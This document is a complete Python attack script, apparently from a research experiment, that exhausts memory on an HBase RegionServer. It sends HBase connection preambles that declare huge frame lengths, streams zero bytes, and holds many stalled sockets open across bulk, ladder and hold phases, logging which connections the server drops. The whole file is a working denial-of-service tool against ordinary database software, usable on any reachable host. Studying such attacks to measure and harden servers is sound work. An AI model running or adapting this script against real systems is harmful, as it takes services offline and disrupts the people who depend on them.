#!/usr/bin/env python3
"""OOM-exp hbase:C10 attacker (design §2.5), Python 3 stdlib only, raw TCP.

Per connection: connect, send the 6-byte preamble b'HBas' + [0, 80] (version 0, auth SIMPLE), the 4-byte big-endian
declared length F (no connection header: this frame is the header frame itself), then F - d zero bytes in 1 MiB slices
(d = 1 MiB for F >= 16 MiB, else F/16), then stop sending and keep the socket open. 0.3 s later test liveness with
recv(1, MSG_PEEK | MSG_DONTWAIT): b'' or ECONNRESET = closed by the server, EAGAIN = held.

Phases: bulk (F = 268,435,456 B, one after another until the first server-closed connection or N_max; or exactly K_c
connections in a control arm), ladder (rungs 64M, 16M, 4M, 1M, 256K, 64K; leave a rung after 3 consecutive
server-closed connections for F >= 4 MiB or E consecutive for F < 4 MiB, after 90 s on the rung, or when the open
connections reach C_max), hold window H (every 15 s: if a held connection was found closed by the server since the last
tick, re-run the ladder from 16 MiB down, same stop rules, within C_max and the end of H), then close every socket.

Usage: c10_attacker.py --host H --port P --mode test|control --nmax N --kc K --cmax C --eloops E --hold 180 --log FILE
       [--phase-file FILE]  (phase markers are also written to the log; the run script reads them)
Log lines (tab separated): kind=CONN idx phase F sent t_connect_ms t_sent_ms state t_closed_ms err
                            kind=PHASE name t_ms detail ; kind=SUMMARY ...
"""
import argparse, errno, os, socket, sys, time

MiB = 1 << 20
L = 268435456
PREAMBLE = b'HBas' + bytes([0, 80])
ZERO = bytes(MiB)


def now():
    return int(time.time() * 1000)


class Conn:
    __slots__ = ('idx', 'phase', 'F', 'sock', 'sent', 't_connect', 't_sent', 'state', 't_closed', 'err')


class Attacker:
    def __init__(self, a):
        self.a = a
        self.log = open(a.log, 'a', buffering=1)
        self.idx = 0
        self.held = []  # Conn objects currently held (open, server has not closed)
        self.closed_held_since_tick = 0
        self.total_opened = 0

    def P(self, *f):
        self.log.write('\t'.join(str(x) for x in f) + '\n')

    def phase(self, name, detail=''):
        self.P('PHASE', name, now(), detail)

    def alive(self, s):
        try:
            d = s.recv(1, socket.MSG_PEEK | socket.MSG_DONTWAIT)
            return d != b''  # data (never expected) = open; b'' = EOF
        except BlockingIOError:
            return True
        except (ConnectionResetError, OSError):
            return False

    def logconn(self, c):
        self.P('CONN', c.idx, c.phase, c.F, c.sent, c.t_connect, c.t_sent, c.state, c.t_closed or '', c.err or '')

    def refresh(self):
        """Re-check every held socket; drop (close our fd, log) those the server closed."""
        keep = []
        for c in self.held:
            if self.alive(c.sock):
                keep.append(c)
            else:
                c.t_closed = now()
                c.state = 'closed-later'
                self.closed_held_since_tick += 1
                self.logconn(c)
                try:
                    c.sock.close()
                except OSError:
                    pass
        self.held = keep
        return len(self.held)

    def one(self, F, phase):
        """Open one stalled connection; return True if held after 0.3 s, False if closed by the server."""
        c = Conn()
        self.idx += 1
        self.total_opened += 1
        c.idx, c.phase, c.F, c.sent, c.t_closed, c.err = self.idx, phase, F, 0, None, None
        d = MiB if F >= 16 * MiB else F // 16
        c.t_connect = now()
        try:
            s = socket.create_connection((self.a.host, self.a.port), timeout=60)
        except OSError as e:
            c.t_sent, c.state, c.err = now(), 'connect-failed', repr(e)[:80]
            self.logconn(c)
            return False
        s.settimeout(None)  # blocking socket: a timeout would make the MSG_DONTWAIT liveness peek poll first (T-S-1a)
        c.sock = s
        try:
            s.sendall(PREAMBLE + F.to_bytes(4, 'big'))
            todo = F - d
            mv = memoryview(ZERO)
            while todo > 0:
                n = min(todo, MiB)
                s.sendall(mv[:n])
                c.sent += n
                todo -= n
        except (BrokenPipeError, ConnectionResetError, socket.timeout, OSError) as e:
            c.t_sent = now()
            c.state, c.t_closed, c.err = 'closed-during-send', now(), repr(e)[:80]
            self.logconn(c)
            try:
                s.close()
            except OSError:
                pass
            return False
        c.t_sent = now()
        time.sleep(0.3)
        if self.alive(s):
            c.state = 'held'
            self.held.append(c)
            self.logconn(c)
            return True
        c.state, c.t_closed = 'closed-after', now()
        self.logconn(c)
        try:
            s.close()
        except OSError:
            pass
        return False

    def bulk(self, n_max, stop_on_close=True):
        self.phase('BULK-START', f'nmax={n_max}')
        held = 0
        for i in range(n_max):
            ok = self.one(L, 'bulk')
            if ok:
                held += 1
            elif stop_on_close:
                break
        self.refresh()
        self.phase('BULK-END', f'held={len(self.held)} opened={i + 1}')

    def ladder(self, rungs, deadline=None, tag='ladder'):
        a = self.a
        for F in rungs:
            t0 = time.time()
            consec = 0
            limit = 3 if F >= 4 * MiB else a.eloops
            n = 0
            why = ''
            while True:
                if deadline is not None and time.time() >= deadline:
                    why = 'deadline'
                    break
                if time.time() - t0 >= 90:
                    why = '90s'
                    break
                if self.refresh() >= a.cmax:
                    why = 'cmax'
                    break
                ok = self.one(F, f'{tag}-{F}')
                n += 1
                consec = 0 if ok else consec + 1
                if consec >= limit:
                    why = f'{limit}-consecutive-closed'
                    break
            self.phase('RUNG-END', f'{tag} F={F} tried={n} why={why} held_total={len(self.held)}')
            if why in ('cmax', 'deadline'):
                return why
        return ''

    def run(self):
        a = self.a
        self.phase('START', f'nofile={__import__("resource").getrlimit(__import__("resource").RLIMIT_NOFILE)} mode={a.mode} nmax={a.nmax} kc={a.kc} cmax={a.cmax} E={a.eloops} hold={a.hold}')
        if a.mode == 'test':
            self.bulk(a.nmax, stop_on_close=True)
            self.phase('LADDER-START')
            self.ladder([64 * MiB, 16 * MiB, 4 * MiB, MiB, 256 * 1024, 64 * 1024])
            self.refresh()
            self.phase('LADDER-END', f'held={len(self.held)}')
        else:
            self.bulk(a.kc, stop_on_close=False)
        t_h = time.time()
        end = t_h + a.hold
        self.closed_held_since_tick = 0
        self.phase('HOLD-START', f'held={len(self.held)}')
        tick = t_h
        while True:
            tick += 15
            if tick > end:
                break
            while time.time() < tick:
                time.sleep(min(0.5, max(0.0, tick - time.time())))
            self.refresh()
            nclosed = self.closed_held_since_tick
            self.closed_held_since_tick = 0
            self.phase('HOLD-TICK', f'held={len(self.held)} closed_since_last={nclosed}')
            if a.mode == 'test' and nclosed > 0:
                self.ladder([16 * MiB, 4 * MiB, MiB, 256 * 1024, 64 * 1024], deadline=end, tag='topup')
        while time.time() < end:
            time.sleep(min(0.5, end - time.time()))
        self.refresh()
        self.phase('HOLD-END', f'held={len(self.held)}')
        for c in self.held:
            try:
                c.sock.close()
            except OSError:
                pass
        self.phase('CLOSED-ALL', f'n={len(self.held)}')
        self.P('SUMMARY', now(), f'opened={self.total_opened}')


def main():
    # the attacker's own fd limit must not cut its connections: raise its soft RLIMIT_NOFILE to the hard limit
    import resource
    soft, hard = resource.getrlimit(resource.RLIMIT_NOFILE)
    resource.setrlimit(resource.RLIMIT_NOFILE, (hard, hard))
    p = argparse.ArgumentParser()
    p.add_argument('--host', required=True)
    p.add_argument('--port', type=int, default=16020)
    p.add_argument('--mode', choices=['test', 'control'], required=True)
    p.add_argument('--nmax', type=int, default=16)
    p.add_argument('--kc', type=int, default=3)
    p.add_argument('--cmax', type=int, required=True)
    p.add_argument('--eloops', type=int, required=True)
    p.add_argument('--hold', type=int, default=180)
    p.add_argument('--log', required=True)
    a = p.parse_args()
    Attacker(a).run()


if __name__ == '__main__':
    main()
